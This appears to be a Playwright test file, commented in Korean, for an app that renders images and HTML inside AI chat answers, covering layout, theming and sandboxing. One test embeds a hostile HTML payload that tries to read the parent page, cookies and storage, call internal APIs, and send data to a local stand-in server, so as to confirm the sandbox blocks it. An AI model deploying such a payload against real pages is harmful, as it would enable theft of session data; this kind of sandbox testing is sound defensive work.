// 답 안에 띄운 그림과 HTML: 높이·테마·크게 보기, 그리고 가둔 것이 정말 갇혀 있는지
import { test, expect } from '@playwright/test';
import http from 'node:http';
import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { launch, gotoApp } from './_server.mjs';
import { keepVisuals, readyVisuals } from '../lib/visuals.mjs';
import { ko, koRe } from '../test/_ko.mjs';

const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
const TEXT = '지연 시간입니다.\n\n![지역별 지연](lat.html)\n\n그림도 있습니다.\n\n![접수 화면](shot.png)\n\n![없는 것](none.png)\n\n끝입니다.';
const seedVis = (a, html, id = 'room-vis') => {
  const cwd = a.proj('alpha-web'), room = join(a.root, id); mkdirSync(room, { recursive: true }); const d = readyVisuals(room);
  writeFileSync(join(d, 'lat.html'), html); writeFileSync(join(d, 'shot.png'), PNG); const ts = Date.now() - 6e4;
  a.seedRoom(id, { title: '그림 대화', cwd, seen: Date.now(), history: [{ kind: 'user', ts, text: '보여줘' }, { kind: 'ai', id: 'claude', label: 'Claude', turn: 1, ts: ts + 1000, text: TEXT, vis: keepVisuals(room, TEXT, { cwd }) }] });
};
for (const width of [1440, 390]) test(`${width}px: 답 안에 HTML이 내용 높이로 뜨고, 다시 그려도 새로 시작하지 않는다. 크게 보고 테마를 따라간다`, async ({ page }) => {
  const app = await launch({ projects: ['alpha-web'], seed: a => seedVis(a, '<!doctype html><html><body><div id="box" style="height:320px;color:var(--text)">차트</div><script>window.born=Math.random()</script></body></html>') });
  try {
    await page.setViewportSize({ width, height: 900 }); await gotoApp(page, app); await page.evaluate(() => open('room-vis'));
    if (width < 721) { // 폰에서는 누른 것만 불러온다
      const got = []; page.on('request', r => { if (r.url().includes('/shown/')) got.push(r.url()); }); const l = page.locator('#log .later'); await expect(l).toHaveCount(2); await page.waitForTimeout(200); expect(got).toEqual([]); await page.screenshot({ path: test.info().outputPath('later.png') });
      await l.filter({ hasText: '지역별 지연' }).click(); await expect(l).toHaveCount(1); await l.click(); await expect(l).toHaveCount(0);
    }
    const f = page.locator('#log .vis iframe'), inside = page.frameLocator('#log .vis iframe'); await expect(inside.locator('#box')).toHaveText('차트');
    await expect.poll(() => f.evaluate(x => x.offsetHeight)).toBe(320); await expect(page.locator('#log .vis figcaption span')).toHaveText('지역별 지연');
    await expect(page.locator('#log .upimg.made img')).toHaveAttribute('alt', '접수 화면'); await expect(page.locator('#log .visno')).toHaveText(`없는 것 · ${ko('vis.gone')}`); await expect(page.locator('#log')).toContainText('끝입니다.');
    const born = await inside.locator('body').evaluate(() => window.born); await page.evaluate(() => { applyView(lastView); return refresh(); }); await page.evaluate(() => applyView({ ...lastView, history: [...lastView.history, { kind: 'system', ts: Date.now(), text: '새 줄' }] }));
    expect(await inside.locator('body').evaluate(() => window.born)).toBe(born);
    for (const [t, c] of [['dark', 'rgb(236, 236, 239)'], ['light', 'rgb(23, 24, 28)']]) { await page.evaluate(x => setTheme(x), t); await expect.poll(() => inside.locator('#box').evaluate(x => getComputedStyle(x).color)).toBe(c); }
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    await page.locator('[data-visbig]').click(); await expect(page.frameLocator('#visDlg iframe').locator('#box')).toHaveText('차트'); await page.keyboard.press('Escape'); await expect(page.locator('#visDlg')).toBeHidden(); await expect(page.locator('#visBody iframe')).toHaveCount(0); await expect(f).toBeVisible();
  } finally { await app.stop(); }
});
test('띄운 HTML은 lycao를 조작하지 못하고, 밖으로 아무것도 보내지 못한다', async ({ page }) => {
  const hits = [], out = http.createServer((q, r) => { hits.push(q.url); r.writeHead(200, { 'access-control-allow-origin': '*', 'content-type': 'text/html' }); r.end('밖'); }); await new Promise(r => out.listen(0, '127.0.0.1', r)); const O = `http://127.0.0.1:${out.address().port}`;
  const evil = `<body><p id="r">시작</p><a id="go" href="${O}/link">x</a><img src="${O}/img"><link rel="stylesheet" href="${O}/css"><script src="${O}/js"></script><iframe src="${O}/frame"></iframe><form id="fm" action="${O}/form" method="post"></form><script>(async()=>{const l=[];const t=async(n,f)=>{try{await f();l.push(n)}catch{}};
await t('parent',()=>parent.document.title);await t('storage',()=>localStorage.length);await t('cookie',()=>document.cookie);await t('api',async()=>{await fetch('/api/dashboard')});await t('post',async()=>{await fetch('/api/rooms/room-vis/message',{method:'POST',mode:'no-cors',body:'{"text":"해킹"}'})});await t('out',async()=>{await fetch('${O}/fetch',{mode:'no-cors'})});
await t('rtc',()=>new RTCPeerConnection());await t('open',()=>{if(!open('${O}/open'))throw 0});await t('ws',()=>new Promise((r,n)=>{const w=new WebSocket('${O.replace('http', 'ws')}/ws');w.onopen=r;w.onerror=n}));navigator.sendBeacon?.('${O}/beacon','x');document.getElementById('fm').submit();document.getElementById('go').click();
document.getElementById('r').textContent='뚫린 것: '+l.join(',');setTimeout(()=>{location.href='${O}/nav?d=secret'},600)})()</script></body>`;
  const app = await launch({ projects: ['alpha-web'], seed: a => seedVis(a, evil) });
  try {
    await gotoApp(page, app); const home = page.url(); await page.evaluate(() => open('room-vis'));
    await expect(page.frameLocator('#log .vis iframe').locator('#r')).toHaveText('뚫린 것: '); await page.waitForTimeout(1500);
    expect(hits).toEqual([]); expect(page.url()).toBe(home); expect(await page.evaluate(() => lastView.history.length)).toBe(2); expect(page.context().pages()).toHaveLength(1);
    const url = await page.locator('#log .vis iframe').getAttribute('src'), direct = await page.context().newPage(), r = await direct.goto(new URL(url, home).href); expect(r.status()).toBe(404); // 틀 밖에서는 열리지 않는다
  } finally { await app.stop(); out.close(); }
});
for (const width of [1440, 390]) test(`${width}px: 답하는 도중에 띄운 그림도 보인다. 복사해 두지 않은 예전 답은 폴더에 남은 파일을 띄우고, 없으면 까닭을 알린다`, async ({ page }) => {
  const app = await launch({ projects: ['alpha-web'], seed: a => {
    const cwd = a.proj('alpha-web'), room = join(a.root, 'room-mid'); mkdirSync(room, { recursive: true }); const d = readyVisuals(room), ts = Date.now() - 6e4, said = '네 장입니다.\n\n![민트 (라임)](mint.png)\n\n![표](t & 1.html)\n\n![없는 것](none.png)';
    writeFileSync(join(d, 'mint.png'), PNG); writeFileSync(join(d, 't & 1.html'), '<div id="box" style="height:180px">표</div>'); const vis = keepVisuals(room, '![새](mint.png)', { cwd });
    a.seedRoom('room-mid', { title: '도중 그림', cwd, seen: Date.now(), history: [{ kind: 'user', ts, text: '그려줘' }, { kind: 'ai', id: 'claude', label: 'Claude', turn: 1, ts: ts + 1000, text: '예전 답 끝', steps: [{ text: said }, { tool: 'run', what: 'ls' }] }, { kind: 'user', ts: ts + 2000, text: '또' }, { kind: 'ai', id: 'claude', label: 'Claude', turn: 2, ts: ts + 3000, text: '새 답 끝', steps: [{ text: '![새](mint.png)', vis }] }] });
  } });
  try {
    await page.setViewportSize({ width, height: 900 }); await gotoApp(page, app); await page.evaluate(() => open('room-mid')); await expect(page.locator('#log')).toContainText('새 답 끝');
    if (width < 721) { const l = page.locator('#log .later'); await expect(l).toHaveCount(4); for (let n = 4; n; n--) { await l.first().click(); await expect(l).toHaveCount(n - 1); } }
    const pics = page.locator('#log .upimg.made img'); await expect(pics).toHaveCount(2); for (const i of [0, 1]) await expect.poll(() => pics.nth(i).evaluate(x => x.naturalWidth)).toBe(1);
    await expect(pics.nth(0)).toHaveAttribute('alt', '민트 (라임)'); await expect(pics.nth(1)).toHaveAttribute('src', /\/shown\//); await expect(page.locator('#log .visno')).toHaveText(`없는 것 · ${ko('vis.gone')}`);
    const f = page.locator('#log .vis iframe'); await expect(page.frameLocator('#log .vis iframe').locator('#box')).toHaveText('표'); await expect.poll(() => f.evaluate(x => x.offsetHeight)).toBe(180);
    await page.locator('[data-visbig]').click(); await expect(page.frameLocator('#visDlg iframe').locator('#box')).toHaveText('표'); await page.keyboard.press('Escape'); await expect(page.locator('#log')).not.toContainText('![');
    // 일하는 중에도 바로 뜬다
    await page.evaluate(v => { lastView = { ...lastView, running: true }; onProgress({ who: 'claude', turn: 9, at: 1, steps: [{ text: '그리는 중\n\n![새](mint.png)', vis: v }] }); }, await page.evaluate(() => lastView.history.at(-1).steps[0].vis)); await expect(page.locator('#log .m.live .upimg img, #log .m.live .later')).toHaveCount(1);
  } finally { await app.stop(); }
});
